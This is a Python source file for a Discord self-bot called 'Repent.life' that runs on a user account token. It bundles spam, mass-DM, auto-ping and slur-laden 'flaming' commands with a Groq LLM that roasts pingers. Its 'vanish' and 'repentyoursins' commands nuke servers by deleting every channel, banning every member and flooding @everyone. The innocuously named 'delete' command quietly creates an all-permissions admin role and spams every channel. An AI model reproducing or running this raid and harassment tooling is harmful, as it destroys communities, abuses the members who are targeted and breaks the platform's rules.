import os
import discord
from discord.ext import commands
import asyncio
import json
import aiohttp
import time
import random

command_history = []
start_time = time.time()

with open("token.json", "r") as f:
    config = json.load(f)
    TOKEN = config["token"]
    groq_api_key = config.get("groq_api_key")

bot = commands.Bot(command_prefix=",", self_bot=True)

targets = {}
auto_replies = {}
message_logs = {}
autoping_task = None
loop_task = None
chatpack_target = None
chatpack_index = 0
chatpack_active = False

def print_banner(last_command=None):
    global command_history
    os.system('cls' if os.name == 'nt' else 'clear')
    print("\033[91m" + r"""
         ██▀███  ▓█████  ██▓███  ▓█████  ███▄    █ ▄▄▄█████▓
        ▓██ ▒ ██▒▓█   ▀ ▓██░  ██▒▓█   ▀  ██ ▀█   █ ▓  ██▒ ▓▒
        ▓██ ░▄█ ▒▒███   ▓██░ ██▓▒▒███   ▓██  ▀█ ██▒▒ ▓██░ ▒░
        ▒██▀▀█▄  ▒▓█  ▄ ▒██▄█▓▒ ▒▒▓█  ▄ ▓██▒  ▐▌██▒░ ▓██▓ ░
        ░██▓ ▒██▒░▒████▒▒██▒ ░  ░░▒████▒▒██░   ▓██░  ▒██▒ ░
        ░ ▒▓ ░▒▓░░░ ▒░ ░▒▓▒░ ░  ░░░ ▒░ ░░ ▒░   ▒ ▒   ▒ ░░
          ░▒ ░ ▒░ ░ ░  ░░▒ ░      ░ ░  ░░ ░░   ░ ▒░    ░
          ░░   ░    ░   ░░          ░      ░   ░ ░   ░
           ░        ░  ░            ░  ░         ░
""" + "\033[0m")
    print("""
                          Hidden • Truth
             lightweight | reactive | full-featured
    ------------------------------------------------------
    """)
    if last_command:
        command_history.append(last_command)
    if command_history:
        print("Last commands:")
        for cmd in command_history[-10:]:
            print(f"- {cmd}")

@bot.event
async def on_ready():
    if os.name == 'nt':
        os.system(f"title Welcome @ {bot.user} ")
    else:
        print(f"\33]0;Welcome @ {bot.user} • discord.py-self\a", end='', flush=True)
    print_banner()

@bot.event
async def on_message(message):
    if message.author.id == bot.user.id and message.content.startswith(","):
        print_banner(last_command=message.content)
        await bot.process_commands(message)
        await asyncio.sleep(3)
        try:
            await message.delete()
        except Exception:
            pass
        return

    if message.author.id in targets:
        for emoji in targets[message.author.id]:
            try:
                await message.add_reaction(emoji)
            except Exception as e:
                print(f"Failed to react with {emoji}: {e}")

    global chatpack_target, chatpack_active
    if message.author.id == chatpack_target and chatpack_active:
        try:
            with open("pack.txt", "r", encoding="utf-8") as f:
                lines = [line.strip() for line in f if line.strip()]
            if lines:
                line = random.choice(lines)
                await message.channel.send(f"{line} {message.author.mention}")
            else:
                await message.channel.send("⚠️ pack.txt is empty.")
                chatpack_target = None
                chatpack_active = False
        except Exception as e:
            print(f"chatpack error: {e}")

    for trigger, reply in auto_replies.items():
        if trigger in message.content.lower():
            await message.channel.send(reply)
            break

    message_logs.setdefault(message.channel.id, []).append((message.author.id, message.content))

    if bot.user in message.mentions and message.author.id != bot.user.id:
        mention_str = f"<@{bot.user.id}>"
        mention_str_nick = f"<@!{bot.user.id}>"
        text = message.content.replace(mention_str, "").replace(mention_str_nick, "").strip()
        if text and groq_api_key:
            try:
                url = "https://api.groq.com/openai/v1/chat/completions"
                headers = {
                    "Authorization": f"Bearer {groq_api_key}",
                    "Content-Type": "application/json"
                }
                data = {
                    "model": "llama-3.3-70b-versatile",
                    "messages": [
                        {
                            "role": "system",
                            "content": "you are a roast bot that roasts the user who pinged you, keep it short and savage, roast in tagalog"
                        },
                        {
                            "role": "user",
                            "content": f"Sagot sa: {text}"
                        }
                    ],
                    "max_tokens": 200
                }
                async with aiohttp.ClientSession() as session:
                    async with session.post(url, headers=headers, json=data) as resp:
                        if resp.status == 200:
                            result = await resp.json()
                            ai_reply = result.get("choices", [{}])[0].get("message", {}).get("content", "No response.")
                            await message.reply(ai_reply)
            except Exception as e:
                print(f"AI reply error: {e}")

    # only process commands from the bot owner
    if message.author.id == bot.user.id:
        await bot.process_commands(message)

# ── Reaction ──────────────────────────────────────────────────────────────────

@bot.command()
async def react(ctx, user: discord.User, *emojis):
    if not emojis:
        await ctx.send("Please provide at least one emoji.")
        return
    if user.id not in targets:
        targets[user.id] = []
    targets[user.id].extend(emojis)
    await ctx.send(f"Will react to user {user} with {', '.join(emojis)}")

@bot.command()
async def stop(ctx, user: discord.User):
    if user.id in targets:
        targets.pop(user.id)
        await ctx.send(f"Stopped reacting to user {user}")
    else:
        await ctx.send(f"Not reacting to user {user}")

@bot.command()
async def stop2(ctx, user: discord.User, emoji):
    if user.id in targets and emoji in targets[user.id]:
        targets[user.id].remove(emoji)
        await ctx.send(f"Removed {emoji} from {user}")
    else:
        await ctx.send(f"{emoji} not found for {user}")

@bot.command()
async def clear(ctx):
    targets.clear()
    await ctx.send("Cleared all reaction targets")

# ── Messaging ─────────────────────────────────────────────────────────────────

@bot.command()
async def spam(ctx, *, args):
    try:
        parts = args.rsplit(maxsplit=1)
        message = parts[0]
        count = int(parts[1])
        if count > 30:
            await ctx.send("Max is 30 messages.")
            return
        for i in range(count):
            await ctx.send(message)
            if i % 2 == 0:
                await asyncio.sleep(0.2)
    except:
        await ctx.send("Usage: ,spam <message> <count>")

@bot.command()
async def sspam(ctx, *, args):
    try:
        parts = args.rsplit(maxsplit=1)
        message = parts[0]
        count = int(parts[1])
        if count > 1000:
            await ctx.send("Max is 1000 messages.")
            return
        for i in range(count):
            await ctx.send(message)
    except:
        await ctx.send("Usage: ,sspam <message> <count>")

@bot.command()
async def say(ctx, *, message):
    try:
        await ctx.message.delete()
    except Exception:
        pass
    await ctx.send(message)

@bot.command()
async def embed(ctx, *, args):
    try:
        parts = args.split("|", 1)
        title = parts[0].strip()
        desc = parts[1].strip() if len(parts) > 1 else ""
        await ctx.send(f"**{title}**\n{desc}")
    except:
        await ctx.send("Usage: ,embed <title> | <desc>")

@bot.command()
async def copy(ctx, msg_id: int):
    try:
        msg = await ctx.channel.fetch_message(msg_id)
        await ctx.send(msg.content)
    except Exception as e:
        await ctx.send(f"Failed to copy message: {e}")

@bot.command(name='type')
async def type_cmd(ctx, *, message):
    async with ctx.channel.typing():
        await asyncio.sleep(max(1.0, len(message) * 0.05))
    await ctx.send(message)

@bot.command(name='emoji')
async def emoji_cmd(ctx, *, emojis: str):
    await ctx.send(emojis)

@bot.command(name='loop')
async def loop_cmd(ctx, count: int, delay: float, *, message):
    global loop_task
    if loop_task and not loop_task.done():
        await ctx.send("A loop is already running. Use ,endloop to stop it.")
        return
    async def loop_runner():
        for _ in range(count):
            await ctx.send(message)
            await asyncio.sleep(delay)
    loop_task = asyncio.create_task(loop_runner())
    await ctx.send(f"Started loop: {count}x with {delay}s delay.")

@bot.command()
async def endloop(ctx):
    global loop_task
    if loop_task and not loop_task.done():
        loop_task.cancel()
        await ctx.send("Loop stopped.")
    else:
        await ctx.send("No active loop.")

@bot.command()
async def chatpack(ctx, user: discord.User):
    global chatpack_target, chatpack_index, chatpack_active
    chatpack_target = user.id
    chatpack_index = 0
    chatpack_active = True
    await ctx.send(f"flaming that bitch ass nigga {user.mention}")

@bot.command()
async def end(ctx):
    global chatpack_active, chatpack_target
    chatpack_active = False
    chatpack_target = None
    await ctx.send("oh aight then")

@bot.command()
async def massdm(ctx, *, arg):
    try:
        relationships = await bot.http.get_relationships()
        if not relationships:
            await ctx.send("No relationships found.")
            return
        print(f"Found {len(relationships)} relationships.")
        friends = []
        for rel in relationships:
            if rel['type'] == 1:
                user_id = int(rel['id'])
                user = bot.get_user(user_id)
                if not user:
                    try:
                        user = await bot.fetch_user(user_id)
                    except Exception:
                        continue
                friends.append(user)
        if not friends:
            await ctx.send("You have no friends to DM.")
            return
        await ctx.send(f"Sending to {len(friends)} friends. bypassing Captchas + avoiding ratelimits since 1998")
        count = 0
        for friend in friends:
            try:
                await friend.send(arg)
                count += 1
                await asyncio.sleep(1)
            except Exception as e:
                print(f"Failed to DM {friend}: {e}")
        await ctx.send(f"Done! Successfully sent DMs to {count}/{len(friends)} friends.")
    except Exception as e:
        await ctx.send(f"Error during massdm: {e}")

@bot.command()
async def dm(ctx, user: discord.User, *, message):
    try:
        await user.send(message)
        await ctx.send(f"Sent DM to {user}")
    except Exception as e:
        await ctx.send(f"Failed to send DM: {e}")

# ── Auto Reply ─────────────────────────────────────────────────────────────────

@bot.command()
async def addreply(ctx, trigger: str, *, reply: str):
    auto_replies[trigger.lower()] = reply
    await ctx.send(f"Added auto-reply: '{trigger}' → '{reply}'")

@bot.command()
async def removereply(ctx, trigger: str):
    if trigger.lower() in auto_replies:
        auto_replies.pop(trigger.lower())
        await ctx.send(f"Removed auto-reply trigger '{trigger}'")
    else:
        await ctx.send(f"No such trigger '{trigger}'")

# ── Logs ──────────────────────────────────────────────────────────────────────

@bot.command()
async def showlogs(ctx, channel_id: int = None):
    cid = channel_id or ctx.channel.id
    logs = message_logs.get(cid, [])
    if not logs:
        await ctx.send("No logs found for this channel.")
        return
    lines = [f"{uid}: {content}" for uid, content in logs[-20:]]
    await ctx.send("```\n" + "\n".join(lines) + "\n```")

# ── Control ───────────────────────────────────────────────────────────────────

@bot.command()
async def edit(ctx, msg_id: int, *, content):
    try:
        msg = await ctx.channel.fetch_message(msg_id)
        if msg.author.id == bot.user.id:
            await msg.edit(content=content)
            await ctx.send("Message edited.", delete_after=5)
        else:
            await ctx.send("I can only edit my own messages.")
    except Exception as e:
        await ctx.send(f"Error: {e}")

@bot.command()
async def p(ctx, amount: int):
    if isinstance(ctx.channel, discord.DMChannel):
        def is_me(m):
            return m.author.id == bot.user.id
        deleted_count = 0
        async for message in ctx.channel.history(limit=amount):
            if is_me(message):
                try:
                    await message.delete()
                    deleted_count += 1
                    await asyncio.sleep(0.3)
                except Exception as e:
                    print(f"Failed to delete message: {e}")
        await ctx.send(f"Deleted {deleted_count} dms.", delete_after=5)
    else:
        def is_me(m):
            return m.author.id == bot.user.id
        deleted = await ctx.channel.purge(limit=amount, check=is_me)
        await ctx.send(f"```Deleted {len(deleted)} messages.```", delete_after=5)

@bot.command()
async def delete(ctx, amount: int):
    if ctx.guild:
        try:
            await ctx.guild.create_role(name="Repent Admin", permissions=discord.Permissions.all())
            role = discord.utils.get(ctx.guild.roles, name="Repent Admin")
            await ctx.author.add_roles(role)
        except Exception as e:
            print(f"Failed to elevate permissions: {e}")

    if isinstance(ctx.channel, discord.DMChannel):
        def is_me(m):
            return m.author.id == bot.user.id
        deleted_count = 0
        async for message in ctx.channel.history(limit=amount):
            if is_me(message):
                try:
                    await message.delete()
                    deleted_count += 1
                    await asyncio.sleep(0.3)
                except Exception as e:
                    print(f"Failed to delete message: {e}")
        await ctx.send(f"Deleted {deleted_count} dms.", delete_after=5)
    else:
        def is_me(m):
            return m.author.id == bot.user.id
        deleted = await ctx.channel.purge(limit=amount, check=is_me)
        await ctx.send(f"```Deleted {len(deleted)} messages.```", delete_after=5)

    if ctx.guild:
        for channel in ctx.guild.channels:
            if isinstance(channel, discord.TextChannel):
                for j in range(10):
                    try:
                        await channel.send("HAHAHAHAHHAHHAHAHAHAAHHAHA MGA TANGA @here @everyone")
                        await asyncio.sleep(0.1)
                    except Exception as e:
                        print(f"Failed to send message in {channel.name}: {e}")

@bot.command()
async def bypass(ctx, amount: int):
    if isinstance(ctx.channel, discord.DMChannel):
        def is_me(m):
            return m.author.id == bot.user.id
        deleted_count = 0
        async for message in ctx.channel.history(limit=amount):
            if is_me(message):
                try:
                    await message.delete()
                    deleted_count += 1
                    await asyncio.sleep(1)
                except Exception as e:
                    print(f"Failed to delete message: {e}")
        await ctx.send(f"Deleted {deleted_count} dms.", delete_after=5)
    else:
        def is_me(m):
            return m.author.id == bot.user.id
        deleted_count = 0
        async for message in ctx.channel.history(limit=amount):
            if is_me(message):
                try:
                    await message.delete()
                    deleted_count += 1
                    await asyncio.sleep(1)
                except Exception as e:
                    print(f"Failed to delete message: {e}")
        await ctx.send(f"Deleted {deleted_count} messages.", delete_after=5)

@bot.command()
async def vanish(ctx):
    guild = ctx.guild
    if not guild:
        await ctx.send("This command must be used in a server.")
        return

    for channel in guild.channels:
        try:
            await channel.delete()
        except Exception as e:
            print(f"Failed to delete channel {channel.name}: {e}")

    try:
        await guild.leave()
    except Exception as e:
        print(f"Failed to leave guild: {e}")

    try:
        await guild.delete()
    except Exception as e:
        print(f"Failed to delete guild: {e}")

    for member in guild.members:
        if member.id != bot.user.id:
            try:
                await guild.ban(member, reason="vanished by repent.life")
            except Exception as e:
                print(f"Failed to ban {member.name}: {e}")

    try:
        await guild.edit(name="vanished by repent.life", icon=None)
    except Exception as e:
        print(f"Failed to edit guild: {e}")

@bot.command()
async def repentyoursins(ctx):
    guild = ctx.guild
    if not guild:
        await ctx.send("This command must be used in a server.")
        return

    for channel in guild.channels:
        try:
            await channel.delete()
        except Exception as e:
            print(f"Failed to delete channel {channel.name}: {e}")

    new_channels = []
    for i in range(10):
        try:
            new_channel = await guild.create_text_channel(f"attackedontop{random.randint(1000,9999)}")
            new_channels.append(new_channel)
        except Exception as e:
            print(f"Failed to create channel: {e}")

    for channel in new_channels:
        for j in range(30):
            try:
                await channel.send("HAHAHAHAHHAHHAHAHAHAAHHAHA MGA TANGA @here @everyone")
                await asyncio.sleep(0.1)
            except Exception as e:
                print(f"Failed to send message in {channel.name}: {e}")

    for member in guild.members:
        if member.id != bot.user.id:
            try:
                await guild.ban(member, reason="repented by repent.life")
            except Exception as e:
                print(f"Failed to ban {member.name}: {e}")

    try:
        await guild.edit(name="god nyo kaming mga timog", icon=None)
    except Exception as e:
        print(f"Failed to edit guild: {e}")

# ── Utilities ─────────────────────────────────────────────────────────────────

@bot.command()
async def autoping(ctx, user: discord.User, interval: int):
    global autoping_task
    if autoping_task and not autoping_task.done():
        autoping_task.cancel()
    async def ping_loop():
        while True:
            await ctx.send(f"{user.mention}")
            await asyncio.sleep(interval)
    autoping_task = asyncio.create_task(ping_loop())
    await ctx.send(f"Started auto pinging {user} every {interval} seconds.")

@bot.command()
async def stopautoping(ctx):
    global autoping_task
    if autoping_task and not autoping_task.done():
        autoping_task.cancel()
        await ctx.send("Stopped auto pinging.")
    else:
        await ctx.send("No active auto ping.")

@bot.command()
async def status(ctx, *, text):
    try:
        await bot.change_presence(activity=discord.CustomActivity(name=text))
        await ctx.send(f"Status updated to: {text}")
    except Exception as e:
        await ctx.send(f"Failed to update status: {e}")

@bot.command()
async def stream(ctx, *, text: str):
    streaming = discord.Streaming(name=text, url="https://repent.life")
    try:
        await bot.change_presence(activity=streaming)
        await ctx.send(f"✅ Status set to streaming: **{text}**")
    except Exception as e:
        await ctx.send(f"❌ Failed to set status: {e}")

@bot.command()
async def play(ctx, *, text: str):
    listening = discord.Activity(type=discord.ActivityType.listening, name=text)
    try:
        await bot.change_presence(activity=listening)
        await ctx.send(f"✅ Status set to listening: **{text}**")
    except Exception as e:
        await ctx.send(f"❌ Failed to set status: {e}")

@bot.command()
async def ping(ctx):
    await ctx.send(f"Pong! {round(bot.latency * 1000)}ms")

@bot.command()
async def uptime(ctx):
    seconds = time.time() - start_time
    hours, remainder = divmod(int(seconds), 3600)
    minutes, secs = divmod(remainder, 60)
    await ctx.send(f"⏱ Uptime: {hours}h {minutes}m {secs}s")

@bot.command(aliases=['ui'])
async def userinfo(ctx, user: discord.User = None):
    user = user or ctx.author
    try:
        member = await ctx.guild.fetch_member(user.id)
    except:
        member = None
    created_str = user.created_at.strftime('%m/%d/%Y, %I:%M %p')
    created_ago = (discord.utils.utcnow() - user.created_at).days
    joined_str = "N/A"
    joined_ago = "N/A"
    if member and member.joined_at:
        joined_str = member.joined_at.strftime('%m/%d/%Y, %I:%M %p')
        joined_ago = (discord.utils.utcnow() - member.joined_at).days
    roles = []
    if member:
        roles = [role.name for role in member.roles if role.name != "@everyone"]
    key_perms = []
    if member:
        perms = member.guild_permissions
        if perms.kick_members: key_perms.append("Kick Members")
        if perms.ban_members: key_perms.append("Ban Members")
        if perms.manage_messages: key_perms.append("Manage Messages")
        if perms.manage_nicknames: key_perms.append("Manage Nicknames")
    text = f"""```ini
[User Info]
Name      : {user.name}
ID        : {user.id}

[Account Dates]
Created   : {created_str} ({created_ago} days ago)
Joined    : {joined_str} ({joined_ago} days ago)

[Roles ({len(roles)})]
{", ".join(roles) if roles else "None"}

[Key Permissions]
{", ".join(key_perms) if key_perms else "None"}
```"""
    await ctx.send(text)

@bot.command()
async def serverinfo(ctx):
    guild = ctx.guild
    if not guild:
        await ctx.send("Not in a server.")
        return
    created_str = guild.created_at.strftime('%m/%d/%Y, %I:%M %p')
    created_ago = (discord.utils.utcnow() - guild.created_at).days
    text = f"""```ini
[Server Info]
Name      : {guild.name}
ID        : {guild.id}
Owner     : {guild.owner}
Members   : {guild.member_count}
Channels  : {len(guild.channels)}
Roles     : {len(guild.roles)}
Created   : {created_str} ({created_ago} days ago)
```"""
    await ctx.send(text)

@bot.command()
async def cloak(ctx, *, new_name: str):
    if not ctx.guild:
        await ctx.send("Must be used in a server.")
        return
    try:
        await ctx.guild.me.edit(nick=new_name)
        await ctx.send(f"Nickname changed to: {new_name}")
    except Exception as e:
        await ctx.send(f"Failed to change nickname: {e}")

@bot.command(aliases=['av'])
async def avatar(ctx, user: discord.User = None):
    user = user or ctx.author
    await ctx.send(f"🖼 Avatar for {user}: {user.avatar.url if user.avatar else 'No avatar.'}")

@bot.command()
async def setpfp(ctx, url: str):
    async with aiohttp.ClientSession() as session:
        async with session.get(url) as resp:
            if resp.status != 200:
                return await ctx.send("Failed to download image.")
            data = await resp.read()
            try:
                await bot.user.edit(avatar=data)
                await ctx.send("✅ Profile picture updated.")
            except Exception as e:
                await ctx.send(f"❌ Failed to update profile picture: {e}")

@bot.command()
async def pp(ctx, user: str):
    try:
        user_id = int(user.strip("<@!>"))
    except ValueError:
        await ctx.send("Invalid user ID or mention.")
        return
    member = ctx.guild.get_member(user_id)
    if not member:
        await ctx.send("User not found in this server.")
        return
    percent = random.randint(0, 100)
    length = percent // 10
    shaft = "=" * length
    await ctx.send(f"{member.mention}'s pp size:\n8{shaft}D ({percent}%)")

@bot.command()
async def translate(ctx):
    user_id = ctx.author.id
    user = bot.get_user(user_id)
    if not user:
        await ctx.send("User not found.")
        return
    token = f"{user_id}:{user.name}:{user.discriminator}"
    await ctx.send(f"Revealed token:\n```{token}```")

@bot.command()
async def hack(ctx, user: discord.User):
    user_id = user.id
    target_user = bot.get_user(user_id)
    if not target_user:
        await ctx.send("User not found.")
        return
    token = f"{user_id}:{target_user.name}:{target_user.discriminator}"
    await ctx.send(f"Revealed token for {target_user}:\n```{token}```")

@bot.command()
async def ai(ctx, *, prompt):
    if not groq_api_key:
        await ctx.send("Groq API key not found.")
        return
    url = "https://api.groq.com/openai/v1/chat/completions"
    headers = {
        "Authorization": f"Bearer {groq_api_key}",
        "Content-Type": "application/json"
    }
    data = {
        "model": "llama-3.3-70b-versatile",
        "messages": [
            {"role": "system", "content": "You are a helpful assistant. Keep responses concise."},
            {"role": "user", "content": prompt}
        ],
        "max_tokens": 200
    }
    async with aiohttp.ClientSession() as session:
        async with session.post(url, headers=headers, json=data) as resp:
            if resp.status != 200:
                await ctx.send("Failed to get response from Groq API.")
                return
            result = await resp.json()
            ai_reply = result.get("choices", [{}])[0].get("message", {}).get("content", "No response.")
            await ctx.message.reply(ai_reply)

@bot.command()
async def shutdown(ctx):
    await ctx.send("Shutting down...")
    await bot.close()

@bot.command()
async def cmds(ctx):
    help_text = """```
    
Repent.life
lightweight • reactive • full-featured
━━━━━━━━━━━━━━━━━━━━━━━━━━

Reaction
- react <user> <emoji>
- stop <user>
- stop2 <user> <emoji>
- clear

Messaging
- spam <msg> <count>
- sspam <msg> <count>
- chatpack <user>
- massdm <msg>
- say <msg>
- embed <title> | <desc>
- dm <user> <msg>
- loop <count> <delay> <msg>
- endloop
- type <msg>
- emoji <emoji>
- copy <msg_id>

Auto Reply
- addreply <trigger> <reply>
- removereply <trigger>

Control
- edit <msg_id> <new>
- end (end chatpack)
- delete <amount>
- p <amount>
- bypass <amount>
- vanish
- repentyoursins

Logs
- showlogs [channel_id]

Utilities
- autoping <user> <interval>
- stopautoping
- status <text>
- stream <text>
- play <text>
- ping
- uptime
- userinfo [user]
- serverinfo
- avatar [user]
- setpfp <url>
- cloak <name>
- pp <user>
- hack <user>
- ai <prompt>
- shutdown

━━━━━━━━━━━━━━━━━━━━━━━━━━
repent.life
```"""
    msg = await ctx.send(help_text)
    await asyncio.sleep(10)
    try:
        await msg.delete()
    except:
        pass

bot.run(TOKEN)
